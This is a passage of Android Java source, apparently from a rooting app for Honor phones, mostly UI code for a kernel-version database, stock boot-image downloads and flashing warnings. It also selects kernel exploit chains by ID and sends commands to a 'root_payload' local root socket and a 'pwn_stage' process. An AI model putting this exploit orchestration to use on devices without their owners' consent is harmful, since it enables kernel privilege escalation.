                action.setText(footerLabel);
                action.setTextColor(C_ACCENT);
                action.setTextSize(12);
                action.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
                action.setPadding(dp(12), dp(8), dp(4), dp(8));
                action.setClickable(true);
                action.setOnClickListener(new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        if (footerAction != null) footerAction.run();
                    }
                });
                footer.addView(action);
            }
            card.addView(footer);
        }

        overlay.addView(card, new FrameLayout.LayoutParams(
                cardW, LinearLayout.LayoutParams.WRAP_CONTENT, Gravity.CENTER));
        overlay.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
            }
        });
        dialog.setContentView(overlay);
        holder[0] = dialog;
        dialog.show();
        Window w = dialog.getWindow();
        if (w != null) {
            w.setBackgroundDrawable(new ColorDrawable(Color.TRANSPARENT));
            w.setLayout(WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.MATCH_PARENT);
            w.clearFlags(WindowManager.LayoutParams.FLAG_DIM_BEHIND);
        }
    }

    private static String kernelStatus(String release) {
        for (String[] k : KERNELS) {
            if (k[0].equals(release)) return k[2];
        }
        return "未在数据库";
    }

    private static String preferredChainForKernel(String release) {
        if ("5.15.194-android13-8-gd1cdcc28f0f7".equals(release)) return CHAIN_143204;
        if (REL.equals(release)) return CHAIN_99491;
        if (generatedAdaptKernel.equals(release) && !generatedAdaptDir.isEmpty()) {
            return CHAIN_99491;
        }
        if (supportsKernel(CHAIN_98260, release)) return CHAIN_98260;
        if (supportsKernel(CHAIN_53361, release)) return CHAIN_53361;
        if (supportsKernel(CHAIN_99491, release)) return CHAIN_99491;
        if (supportsKernel(CHAIN_143204, release)) return CHAIN_143204;
        if (supportsKernel(CHAIN_43499, release)) return CHAIN_43499;
        return null;
    }

    private static String chainListForKernel(String release) {
        StringBuilder sb = new StringBuilder();
        if (supportsKernel(CHAIN_99491, release)) appendChainName(sb, "99491");
        if (supportsKernel(CHAIN_98260, release)) appendChainName(sb, "98260");
        if (supportsKernel(CHAIN_53361, release)) appendChainName(sb, "53361");
        if (supportsKernel(CHAIN_143204, release)) appendChainName(sb, "143204");
        if (supportsKernel(CHAIN_43499, release)) appendChainName(sb, "43499");
        return sb.toString();
    }

    private static void appendChainName(StringBuilder sb, String name) {
        if (sb.length() > 0) sb.append(" / ");
        sb.append(name);
    }

    private String trStatus(String status) {
        if ("已验证".equals(status)) return tr("已验证", "verified");
        if ("实验适配".equals(status)) return tr("实验适配", "experimental");
        if ("需本机适配".equals(status)) return tr("需本机适配", "needs on-device adaptation");
        return tr(status, "not in database");
    }

    private void showDatabaseDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int cp = dp(16);
        content.setPadding(cp, dp(4), cp, dp(10));

        List<String> modelNames = new ArrayList<>();
        for (String[] r : MODEL_VERSIONS) {
            if (!modelNames.contains(r[0])) modelNames.add(r[0]);
        }
        int verifiedCount = 0;
        for (String[] r : MODEL_VERSIONS) {
            if ("已验证".equals(kernelStatus(kernelReleaseForShort(r[2])))) {
                verifiedCount++;
            }
        }

        LinearLayout metrics = new LinearLayout(this);
        metrics.setOrientation(LinearLayout.HORIZONTAL);
        metrics.setGravity(Gravity.CENTER_VERTICAL);
        metrics.setBackground(rounded(C_ROW, C_STROKE, 18));
        int mp = dp(12);
        metrics.setPadding(mp, dp(12), mp, dp(12));
        addMetricCell(metrics, String.valueOf(modelNames.size()),
                tr("机型", "Models"), C_TEXT);
        addMetricDivider(metrics);
        addMetricCell(metrics, String.valueOf(MODEL_VERSIONS.length),
                tr("内核版本", "Kernels"), C_TEXT);
        addMetricDivider(metrics);
        addMetricCell(metrics, String.valueOf(verifiedCount),
                tr("已验证内核", "Verified"), C_ACCENT);
        LinearLayout.LayoutParams metricLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        metricLp.bottomMargin = dp(10);
        content.addView(metrics, metricLp);

        LinearLayout legend = new LinearLayout(this);
        legend.setOrientation(LinearLayout.HORIZONTAL);
        legend.setGravity(Gravity.CENTER_VERTICAL);
        legend.setPadding(dp(2), 0, 0, dp(2));
        addLegendItem(legend, tr("已验证", "Verified"), C_ACCENT);
        addLegendItem(legend, tr("实验适配", "Experimental"), C_WARN);
        content.addView(legend);

        if (hasAapAn00Files() || hasHonor90GtFiles()) {
            boolean is90gt = hasHonor90GtFiles();
            String[][] files = is90gt ? DEVICE_IMAGE_FILES_90GT : DEVICE_IMAGE_FILES;
            int imageCount = deviceImageFileCount(files);
            String fileSlot = currentBootSlotLabel();
            if (fileSlot.isEmpty()) fileSlot = "—";
            String subtitle;
            if (is90gt) {
                subtitle = tr("荣耀 90 GT (MAG-AN00) · 当前启动：" + fileSlot
                                + " 槽 · 本机镜像参考 · A/B 共 " + imageCount
                                + " 个镜像 + 2 个内核适配资料",
                        "Honor 90 GT (MAG-AN00) · Current slot: " + fileSlot
                                + " · local image reference · " + imageCount
                                + " images across A/B + 2 kernel adaptation files");
            } else {
                subtitle = tr("荣耀 WIN (AAP-AN00) · 当前启动：" + fileSlot
                                + " 槽 · A/B 共 " + imageCount
                                + " 个镜像 + 2 个内核适配资料",
                        "Honor WIN (AAP-AN00) · Current slot: " + fileSlot
                                + " · " + imageCount
                                + " images across A/B + 2 kernel adaptation files");
            }
            addSelectorRow(content, false,
                    tr("本机镜像文件", "Device image files"),
                    subtitle,
                    C_MUTED, null, C_MUTED, "",
                    new View.OnClickListener() {
                        public void onClick(View v) {
                            showDeviceFilesDialog();
                        }
                    });
        }

        addSection(content, tr("机型内核库", "Model kernel library"));
        int screenW = getResources().getDisplayMetrics().widthPixels;
        int chipWidth = screenW - dp(96);
        for (String modelName : modelNames) {
            String code = "";
            int count = 0;
            for (String[] r : MODEL_VERSIONS) {
                if (!r[0].equals(modelName)) continue;
                if (code.isEmpty()) code = r[1];
                count++;
            }
            boolean modelCurrent = modelName.equals(targetModelName);
            LinearLayout group = new LinearLayout(this);
            group.setOrientation(LinearLayout.VERTICAL);
            group.setBackground(rounded(C_ROW, C_STROKE, 16));
            group.setPadding(dp(12), dp(10), dp(12), dp(11));

            LinearLayout head = new LinearLayout(this);
            head.setOrientation(LinearLayout.HORIZONTAL);
            head.setGravity(Gravity.CENTER_VERTICAL);
            LinearLayout nameCol = new LinearLayout(this);
            nameCol.setOrientation(LinearLayout.VERTICAL);
            nameCol.setLayoutParams(new LinearLayout.LayoutParams(
                    0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
            TextView nameView = new TextView(this);
            nameView.setText(modelName);
            nameView.setTextColor(modelCurrent ? C_ACCENT : C_TEXT);
            nameView.setTextSize(13);
            nameView.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
            nameCol.addView(nameView);
            TextView codeView = new TextView(this);
            codeView.setText(code);
            codeView.setTextColor(C_MUTED);
            codeView.setTextSize(9);
            codeView.setTypeface(Typeface.MONOSPACE);
            codeView.setPadding(0, dp(3), 0, 0);
            nameCol.addView(codeView);
            head.addView(nameCol);
            TextView countView = new TextView(this);
            countView.setText(count + " " + tr("个内核", "kernels"));
            countView.setTextColor(C_MUTED);
            countView.setTextSize(9);
            countView.setPadding(dp(8), 0, 0, 0);
            head.addView(countView);
            group.addView(head);

            List<TextView> chips = new ArrayList<>();
            for (String[] r : MODEL_VERSIONS) {
                if (!r[0].equals(modelName)) continue;
                String release = kernelReleaseForShort(r[2]);
                String version = kernelVersionForRelease(release);
                int sameVersion = 0;
                for (String[] other : MODEL_VERSIONS) {
                    if (!other[0].equals(modelName)) continue;
                    if (kernelVersionForRelease(kernelReleaseForShort(other[2]))
                            .equals(version)) {
                        sameVersion++;
                    }
                }
                String label = sameVersion > 1 ? version + " · " + r[2] : version;
                boolean selected = modelCurrent && r[2].equals(targetKernelShort);
                boolean verified = "已验证".equals(kernelStatus(release));
                boolean unknown = "未在数据库".equals(kernelStatus(release));
                chips.add(makeKernelChip(label, selected, verified, unknown));
            }
            addChipFlow(group, chips, chipWidth);

            LinearLayout.LayoutParams glp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            glp.bottomMargin = dp(10);
            content.addView(group, glp);
        }

        String subtitle = tr("当前设备：", "Current device: ") + deviceName()
                + " · " + kernelVersionForRelease(currentKernel());
        String currentSlot = currentBootSlotLabel();
        if (!currentSlot.isEmpty()) {
            subtitle += " · " + tr("启动槽位：", "Boot slot: ") + currentSlot;
        }
        String footer = tr("当前目标：", "Selected target: ") + targetModelName
                + " · " + kernelVersionForRelease(targetKernelRelease);
        showCardDialog("DATABASE", tr("数据库概览", "Database overview"),
                subtitle, content, footer, tr("关闭", "Close"),
                holder, null, 0.70f);
    }

    private boolean hasAapAn00Files() {
        return "AAP-AN00".equalsIgnoreCase(Build.MODEL);
    }

    private boolean hasHonor90GtFiles() {
        return "MAG-AN00".equalsIgnoreCase(Build.MODEL)
                && DEVICE_FILES_FINGERPRINT_90GT.equals(Build.FINGERPRINT);
    }

    private boolean isHonor90Gt143204Kernel() {
        return "5.15.194-android13-8-gd1cdcc28f0f7".equals(currentKernel());
    }

    private boolean isHonor90GtBestUptime(long uptimeSec) {
        return isHonor90Gt143204Kernel() && uptimeSec >= MIN_UPTIME_SEC
                && uptimeSec <= HONOR90GT_BEST_UPTIME_SEC;
    }

    /** Send a command to root_payload's local root socket without ADB/Shizuku. */
    private String rootSocketExec(String cmd) {
        String escaped = cmd == null ? "" : cmd.replace("'", "'\\''");
        return Shell.execLocal("cd /data/local/tmp/cve143204 && printf '%s\\n' '"
                + escaped + "' | ./root_socket_client 2>&1", 60000L);
    }

    /** pidof can be polluted/empty oddly in some shells; verify /proc/<pid>/comm. */
    private boolean pwnStageRunningNow() {
        try {
            String raw = firstLine(Shell.exec("pidof pwn_stage 2>/dev/null"));
            if (raw == null) return false;
            raw = raw.trim();
            if (raw.isEmpty()) return false;
            for (String p : raw.split("\\s+")) {
                if (p.isEmpty()) continue;
                String comm = firstLine(Shell.exec("cat /proc/" + p + "/comm 2>/dev/null"));
                if (comm != null && "pwn_stage".equals(comm.trim())) {
                    append("[*] 当前 pwn_stage 正在运行，PID=" + p + "\n");
                    return true;
                }
            }
            append("[!] pidof pwn_stage 返回可疑值 [" + raw
                    + "] 但 /proc/<pid>/comm 不是 pwn_stage，按误报忽略\n");
            return false;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static int deviceImageFileCount(String[][] files) {
        int n = 0;
        for (String[] f : files) {
            if (!"通用".equals(f[1])) n++;
        }
        return n;
    }

    private static double deviceImageSizeMb(String size) {
        try {
            String t = size.trim();
            if (t.endsWith("MB")) return Double.parseDouble(t.substring(0, t.length() - 2).trim());
            if (t.endsWith("KB")) return Double.parseDouble(t.substring(0, t.length() - 2).trim()) / 1024.0;
        } catch (Throwable ignored) {}
        return 0;
    }

    private static double deviceImageTotalMb(String[][] files) {
        double sum = 0;
        for (String[] f : files) {
            if (!"通用".equals(f[1])) sum += deviceImageSizeMb(f[2]);
        }
        return sum;
    }

    private boolean deviceFilesMatchBuild() {
        return DEVICE_FILES_FINGERPRINT.equals(Build.FINGERPRINT)
                && HONEY_REL.equals(currentKernel());
    }

    private void showDeviceFilesDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        String currentSlot = currentBootSlotLabel();
        if (!"A".equals(currentSlot) && !"B".equals(currentSlot)) currentSlot = "B";
        String otherSlot = "A".equals(currentSlot) ? "B" : "A";
        boolean is90gt = hasHonor90GtFiles();
        final String[][] files = is90gt ? DEVICE_IMAGE_FILES_90GT : DEVICE_IMAGE_FILES;
        final String tag = is90gt ? DEVICE_FILES_TAG_90GT : DEVICE_FILES_TAG;
        final String fingerprint = is90gt
                ? DEVICE_FILES_FINGERPRINT_90GT : DEVICE_FILES_FINGERPRINT;
        final String modelLabel = is90gt
                ? "荣耀 90 GT (MAG-AN00)" : "荣耀 WIN (AAP-AN00)";
        int imageCount = deviceImageFileCount(files);
        int totalMb = (int) Math.round(deviceImageTotalMb(files));
        addCallout(content, tr(
                "当前机型启动的是 " + currentSlot + " 槽；" + otherSlot + " 槽为备用槽。\n"
                        + "共有 A/B 两槽 " + imageCount + " 个镜像（共约 " + totalMb
                        + " MB），当前两槽镜像内容一致。\n"
                        + "另附两槽共用的 vmlinux.btf 和 kernel-config.gz 内核适配资料，不是可刷写镜像。\n"
                        + "点击文件名打开下载；刷写前请核对槽位和 SHA-256。",
                "This device currently boots from slot " + currentSlot
                        + "; slot " + otherSlot + " is the backup slot.\n"
                        + "There are " + imageCount + " images across slots A/B (about "
                        + totalMb + " MB); the two slots currently contain identical images.\n"
                        + "Two shared kernel adaptation files (vmlinux.btf and kernel-config.gz) "
                        + "are also provided; they are not flashable images.\n"
                        + "Tap a file to download it; verify the slot and SHA-256 before flashing."),
                C_MUTED);
        if (is90gt) {
            addCallout(content, tr(
                    "本机镜像参考：以下文件对应当前 荣耀 90 GT（MAG-AN00 / 11.0.0.125 / "
                            + "SP1C00E125R8P2），已检测到匹配的系统版本与内核。",
                    "Local image reference: these files match the current Honor 90 GT "
                            + "(MAG-AN00 / 11.0.0.125 / SP1C00E125R8P2). The system version "
                            + "and kernel were detected as matching."), C_MUTED);
        }
        if (!is90gt && !deviceFilesMatchBuild()) {
            addCallout(content, tr(
                    "注意：这些镜像对应另一系统版本的指纹（" + fingerprint
                            + "），与当前系统指纹/内核不一致。只可用于对应版本设备的备份或研究，"
                            + "不要在当前系统直接刷入。",
                    "Note: these images belong to another system fingerprint ("
                            + fingerprint + ") and do not match the current "
                            + "system/kernel. They are only for backups or research on the "
                            + "matching build; do not flash them on the current system."),
                    C_WARN);
        }
        Button help = makeButton(tr("查看使用说明", "View usage notes"),
                C_BTN, C_TEXT);
        help.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                showDeviceFilesHelpDialog();
            }
        });
        content.addView(help, dialogButtonParams());
        String[] slots = new String[]{currentSlot, otherSlot};
        for (String slot : slots) {
            boolean isCurrent = slot.equals(currentSlot);
            addSection(content, tr(slot + " 槽 · " + (isCurrent ? "当前启动" : "备用槽"),
                    "Slot " + slot + " · " + (isCurrent ? "current boot" : "backup")));
            for (final String[] file : files) {
                if (!slot.equals(file[1])) continue;
                final String name = file[0];
                final String size = file[2];
                final String kind = file[3];
                final String hash = file[4];
                addSelectorRow(content, false, name,
                        size + " · " + kind
                                + " · SHA-256 " + hash.substring(0, 12) + "…",
                        C_MUTED, null, C_MUTED, "",
                        new View.OnClickListener() {
                            public void onClick(View v) {
                                openDownloadUrl(Sources.releaseAssetUrl(MainActivity.this, tag, name), name);
                            }
                });
            }
        }
        boolean hasCommon = false;
        for (String[] file : files) {
            if ("通用".equals(file[1])) hasCommon = true;
        }
        if (hasCommon) {
            addSection(content, tr("两槽共用 · 内核适配资料",
                    "Shared by both slots · kernel adaptation files"));
            for (final String[] file : files) {
                if (!"通用".equals(file[1])) continue;
                final String name = file[0];
                final String size = file[2];
                final String kind = file[3];
                final String hash = file[4];
                addSelectorRow(content, false, name,
                        size + " · " + kind
                                + " · SHA-256 " + hash.substring(0, 12) + "…",
                        C_MUTED, null, C_MUTED, "",
                        new View.OnClickListener() {
                            public void onClick(View v) {
                                openDownloadUrl(Sources.releaseAssetUrl(MainActivity.this, tag, name), name);
                            }
                        });
            }
        }
        showCardDialog("DEVICE FILES", tr("本机镜像文件", "Device image files"),
                modelLabel + " · " + tr("当前启动：", "Current boot: ") + currentSlot + " 槽",
                content, tr("点击文件下载", "Tap a file to download"),
                Sources.sourceLabel(this),
                holder, new Runnable() {
                    public void run() {
                        openDownloadUrl(Sources.releasePageUrl(MainActivity.this, tag), "device files");
                    }
                }, 0.62f);
    }

    private void showDeviceFilesHelpDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        String currentSlot = currentBootSlotLabel();
        if (!"A".equals(currentSlot) && !"B".equals(currentSlot)) currentSlot = "B";
        String otherSlot = "A".equals(currentSlot) ? "B" : "A";
        addCallout(content, tr(
                "这些是当前槽位的原始镜像，不是已经打好永久 root 的镜像。"
                        + "只能用于备份/恢复，或按官方工具说明作为打补丁的基础镜像。",
                "These are original images from the current slot, not pre-rooted "
                        + "permanent root images. Use them only for backup/restore, or as "
                        + "the base image for patching according to the official tool docs."),
                C_WARN);
        addCallout(content, tr(
                "未解锁 bootloader 时不要刷入修补过的 boot / init_boot 等未签名镜像。"
                        + "bootloader 校验会失败，可能导致无法开机；严重时需要救砖或送修，个别机型可能永久变砖。",
                "Do not flash patched boot / init_boot or other unsigned images while the "
                        + "bootloader is locked. Boot verification will fail, which can make the "
                        + "device unbootable; recovery may require rescue flashing or service, and "
                        + "some devices can be permanently bricked."),
                C_WARN);
        addSection(content, tr("分别是什么", "What each image is for"));
        addNote(content, tr(
                "boot_x.img：boot 分区镜像，包含内核和启动数据。\n"
                        + "init_boot_x.img：init_boot 镜像，包含通用 ramdisk；部分设备的永久 root 方案会修改它。\n"
                        + "vendor_boot_x.img：vendor_boot 镜像，包含厂商 ramdisk/DTB 等；通常不是 root 目标，主要用于恢复和分析。\n"
                        + "dtbo_x.img：设备树叠加镜像；vbmeta*.img：验证启动元数据。它们通常不是临时 root 目标，主要用于恢复和分析。\n"
                        + "vmlinux.btf：当前内核的 BTF 类型信息，不是可刷写镜像；用于生成临时 root 的 profile 等适配资料。\n"
                        + "kernel-config.gz：当前内核配置，不是可刷写镜像；用于生成适配资料时判断内核配置项。",
                "boot_x.img: boot image with the kernel and boot data.\n"
                        + "init_boot_x.img: init_boot image with the generic ramdisk; some "
                        + "permanent root methods patch this partition.\n"
                        + "vendor_boot_x.img: vendor_boot image with vendor ramdisk/DTB; "
                        + "usually not a root target, mainly for restore and analysis.\n"
                        + "dtbo_x.img: device tree overlay; vbmeta*.img: verified boot metadata. "
                        + "They are usually not temporary-root targets, mainly for restore and analysis.\n"
                        + "vmlinux.btf: BTF type information for the current kernel; not a "
                        + "flashable image, used to generate temporary-root adaptation data.\n"
                        + "kernel-config.gz: current kernel configuration; not a flashable "
                        + "image, used when generating adaptation data."));
        addSection(content, tr("临时 root 适配用途", "Temporary-root adaptation"));
        addNote(content, tr(
                "vmlinux.btf 和 kernel-config.gz 不需要刷入任何分区。它们与 boot_x.img"
                        + " 一起，供“适配手机”和后续适配工具生成当前内核的 profile、ko-syms；"
                        + "生成的适配资料用于匹配漏洞链和临时 root，不是永久 root 镜像。",
                "vmlinux.btf and kernel-config.gz are not flashed to any partition. Together with "
                        + "boot_x.img they let Self-adapt and an adaptation tool generate the "
                        + "profile and ko-syms for this kernel. Those generated files are used "
                        + "to match the exploit chain and temporary root, not as a permanent-root image."));
        addSection(content, tr("使用前确认", "Before flashing"));
        addNote(content, tr(
                "必须是同一机型、同一系统指纹、同一内核。当前启动 " + currentSlot
                        + " 槽；" + otherSlot + " 槽为备用槽，A/B 槽不要混刷。"
                        + "确认 bootloader 已解锁；未解锁时刷入修补镜像会校验失败，可能导致无法开机/变砖。"
                        + "解锁可能清除数据并失去保修。",
                "Use only on the same model, system fingerprint, and kernel. This device "
                        + "boots from slot " + currentSlot + "; slot " + otherSlot
                        + " is backup. Do not mix A/B slots. Confirm the bootloader is "
                        + "unlocked; flashing a patched image while locked fails verification "
                        + "and can make the device unbootable/bricked. Unlocking may wipe data "
                        + "and void the warranty."));
        addSection(content, tr("永久 root 与恢复", "Permanent root and restore"));
        addNote(content, tr(
                "临时 root 不需要刷这些镜像。永久 root 请按 KernelSU / APatch 官方文档，"
                        + "对正确分区打补丁后再刷；不要直接刷未打补丁的原厂镜像来获得 root。"
                        + "恢复时只刷对应槽位，并核对 SHA-256。刷错可能导致无法开机、"
                        + "数据损坏或需要救砖。",
                "Temporary root does not require flashing these images. For permanent root, "
                        + "patch the correct partition using the official KernelSU / APatch "
                        + "instructions; do not flash unpatched stock images expecting root. "
                        + "Restore only the matching slot and verify SHA-256. Flashing the wrong "
                        + "image may prevent booting, corrupt data, or require recovery."));
        showCardDialog("USAGE", tr("镜像使用说明", "Image usage notes"),
                tr("荣耀 WIN (AAP-AN00) · 当前启动：" + currentSlot + " 槽",
                        "Honor WIN (AAP-AN00) · Current boot: slot " + currentSlot),
                content, "", tr("关闭", "Close"), holder, null, 0.66f);
    }

    private void addMetricCell(LinearLayout parent, String value, String label, int valueColor) {
        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setGravity(Gravity.CENTER_HORIZONTAL);
        col.setLayoutParams(new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView valueView = new TextView(this);
        valueView.setText(value);
        valueView.setTextColor(valueColor);
        valueView.setTextSize(21);
        valueView.setTypeface(Typeface.create("sans-serif-light", Typeface.NORMAL));
        valueView.setGravity(Gravity.CENTER_HORIZONTAL);
        col.addView(valueView);
        TextView labelView = new TextView(this);
        labelView.setText(label);
        labelView.setTextColor(C_MUTED);
        labelView.setTextSize(9);
        labelView.setGravity(Gravity.CENTER_HORIZONTAL);
        labelView.setPadding(0, dp(2), 0, 0);
        col.addView(labelView);
        parent.addView(col);
    }

    private void addMetricDivider(LinearLayout parent) {
        View line = new View(this);
        line.setBackgroundColor(C_STROKE);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(dp(1), dp(26));
        parent.addView(line, lp);
    }

    private void addLegendItem(LinearLayout parent, String label, int color) {
        View dot = new View(this);
        dot.setBackground(dotIndicator(color));
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(dp(6), dp(6));
        dlp.rightMargin = dp(5);
        parent.addView(dot, dlp);
        TextView text = new TextView(this);
        text.setText(label);
        text.setTextColor(C_MUTED);
        text.setTextSize(9);
        text.setPadding(0, 0, dp(12), 0);
        parent.addView(text);
    }

    private TextView makeKernelChip(String label, boolean selected,
                                    boolean verified, boolean unknown) {
        TextView chip = new TextView(this);
        chip.setText(label);
        chip.setTextSize(11);
        chip.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        int bg;
        int fg;
        int stroke;
        if (selected) {
            bg = C_ACCENT;
            fg = C_ACCENT_FG;
            stroke = 0;
        } else if (unknown) {
            bg = C_ROW;
            fg = C_RED;
            stroke = C_STROKE;
        } else if (verified) {
            bg = C_ROW_CURRENT;
            fg = C_ACCENT;
            stroke = C_ACCENT_DIM;
        } else {
            bg = C_BTN;
            fg = C_WARN;
            stroke = C_STROKE;
        }
        chip.setTextColor(fg);
        chip.setBackground(rounded(bg, stroke, 12));
        chip.setPadding(dp(10), dp(5), dp(10), dp(5));
        return chip;
    }

    private void addChipFlow(LinearLayout parent, List<TextView> chips, int maxWidth) {
        LinearLayout row = null;
        int used = 0;
        int gap = dp(6);
        for (TextView chip : chips) {
            chip.measure(View.MeasureSpec.makeMeasureSpec(0, View.MeasureSpec.UNSPECIFIED),
                    View.MeasureSpec.makeMeasureSpec(0, View.MeasureSpec.UNSPECIFIED));
            int w = chip.getMeasuredWidth();
            if (row == null || used + w + gap > maxWidth) {
                row = new LinearLayout(this);
                row.setOrientation(LinearLayout.HORIZONTAL);
                row.setGravity(Gravity.CENTER_VERTICAL);
                LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                        LinearLayout.LayoutParams.MATCH_PARENT,
                        LinearLayout.LayoutParams.WRAP_CONTENT);
                rlp.topMargin = dp(8);
                parent.addView(row, rlp);
                used = 0;
            }
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.WRAP_CONTENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            lp.rightMargin = gap;
            row.addView(chip, lp);
            used += w + gap;
        }
    }

    private void addStepRow(LinearLayout parent, String index, String title, String subtitle) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.TOP);
        row.setPadding(0, dp(10), 0, 0);

        TextView num = new TextView(this);
        num.setText(index);
        num.setTextColor(C_ACCENT);
        num.setTextSize(10);
        num.setGravity(Gravity.CENTER);
        num.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        num.setBackground(rounded(C_ROW_CURRENT, C_ACCENT_DIM, 12));
        LinearLayout.LayoutParams nlp = new LinearLayout.LayoutParams(dp(24), dp(24));
        nlp.rightMargin = dp(10);
        row.addView(num, nlp);

        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setLayoutParams(new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView titleView = new TextView(this);
        titleView.setText(title);
        titleView.setTextColor(C_TEXT);
        titleView.setTextSize(12);
        titleView.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        col.addView(titleView);
        TextView subView = new TextView(this);
        subView.setText(subtitle);
        subView.setTextColor(C_MUTED);
        subView.setTextSize(10);
        subView.setLineSpacing(0f, 1.15f);
        subView.setPadding(0, dp(2), 0, 0);
        col.addView(subView);
        row.addView(col);
        parent.addView(row);
    }

    private void addPathBlock(LinearLayout parent, String label, String path) {
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackground(rounded(C_ROW, C_STROKE, 14));
        box.setPadding(dp(12), dp(10), dp(12), dp(10));
        TextView labelView = new TextView(this);
        labelView.setText(label);
        labelView.setTextColor(C_MUTED);
        labelView.setTextSize(9);
        labelView.setLetterSpacing(0.06f);
        box.addView(labelView);
        TextView pathView = new TextView(this);
        pathView.setText(path);
        pathView.setTextColor(C_TEXT);
        pathView.setTextSize(10);
        pathView.setTypeface(Typeface.MONOSPACE);
        pathView.setLineSpacing(0f, 1.15f);
        pathView.setPadding(0, dp(4), 0, 0);
        box.addView(pathView);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(10);
        parent.addView(box, lp);
    }

    private void addCallout(LinearLayout parent, String text, int color) {
        TextView view = new TextView(this);
        view.setText(text);
        view.setTextColor(color);
        view.setTextSize(10);
        view.setLineSpacing(0f, 1.2f);
        view.setBackground(rounded(C_ROW, C_STROKE, 14));
        view.setPadding(dp(12), dp(10), dp(12), dp(10));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(10);
        parent.addView(view, lp);
    }

    private void addFileRow(LinearLayout parent, String name, String description) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setBackground(rounded(C_ROW, C_STROKE, 14));
        row.setPadding(dp(12), dp(9), dp(12), dp(9));
        TextView nameView = new TextView(this);
        nameView.setText(name);
        nameView.setTextColor(C_ACCENT);
        nameView.setTextSize(10);
        nameView.setTypeface(Typeface.MONOSPACE);
        row.addView(nameView);
        TextView desc = new TextView(this);
        desc.setText(description);
        desc.setTextColor(C_MUTED);
        desc.setTextSize(9);
        desc.setPadding(dp(12), 0, 0, 0);
        row.addView(desc, new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(6);
        parent.addView(row, lp);
    }

    private void addChoiceOptionRow(LinearLayout parent, boolean selected,
                                    String title, String subtitle, View.OnClickListener click) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setBackground(selectorRowBackground(selected));
        int p = dp(14);
        row.setPadding(p, dp(12), p, dp(12));
        row.setClickable(true);
        row.setFocusable(true);

        View dot = new View(this);
        dot.setBackground(dotIndicator(selected ? C_ACCENT : C_MUTED));
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(dp(7), dp(7));
        dlp.rightMargin = dp(11);
        row.addView(dot, dlp);

        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setLayoutParams(new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView titleView = new TextView(this);
        titleView.setText(title);
        titleView.setTextColor(selected ? C_ACCENT : C_TEXT);
        titleView.setTextSize(14);
        titleView.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        col.addView(titleView);
        TextView subView = new TextView(this);
        subView.setText(subtitle);
        subView.setTextColor(C_MUTED);
        subView.setTextSize(10);
        subView.setPadding(0, dp(3), 0, 0);
        col.addView(subView);
        row.addView(col);

        TextView check = new TextView(this);
        check.setText(selected ? "✓" : "");
        check.setTextColor(C_ACCENT);
        check.setTextSize(15);
        row.addView(check);
        row.setOnClickListener(click);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(8);
        parent.addView(row, lp);
    }

